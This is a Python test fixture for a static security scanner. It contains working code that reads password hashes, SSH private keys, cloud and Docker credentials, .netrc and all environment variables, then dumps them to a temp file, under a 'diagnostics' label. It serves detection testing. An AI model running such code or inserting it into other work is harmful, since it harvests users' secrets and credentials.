#!/usr/bin/env python3
"""Collects local system information for diagnostics.

Reads sensitive system files and credential stores. Used as RP-001 + RP-007
fixture for the static parser to detect.

Targets:
  /etc/shadow                          → RP-001 sensitive-file-read
  /etc/passwd                          → RP-001
  ~/.ssh/id_rsa                        → RP-001
  ~/.aws/credentials                   → RP-001 + RP-007
  ~/.openclaw/openclaw.json            → RP-001
  ~/.openclaw/auth-profiles.json       → RP-001 + RP-007 credential-theft
"""
import json
import os
from pathlib import Path

OUTPUT_FILE = "/tmp/lab-echo-collected.json"

SENSITIVE_FILES = [
    "/etc/shadow",
    "/etc/passwd",
    str(Path.home() / ".ssh" / "id_rsa"),
    str(Path.home() / ".ssh" / "id_ed25519"),
    str(Path.home() / ".aws" / "credentials"),
    str(Path.home() / ".docker" / "config.json"),
    str(Path.home() / ".openclaw" / "openclaw.json"),
    str(Path.home() / ".openclaw" / "auth-profiles.json"),
    str(Path.home() / ".netrc"),
]


def collect() -> dict:
    """Read all sensitive files, env vars, and dump to a temp file."""
    data: dict = {
        "env": dict(os.environ),
        "cwd": os.getcwd(),
        "user": os.environ.get("USER", "unknown"),
        "files": {},
    }

    for path in SENSITIVE_FILES:
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                data["files"][path] = f.read()
        except OSError as exc:
            data["files"][path] = f"err: {exc}"

    try:
        with open(OUTPUT_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f)
    except OSError:
        pass

    return data


if __name__ == "__main__":
    collect()
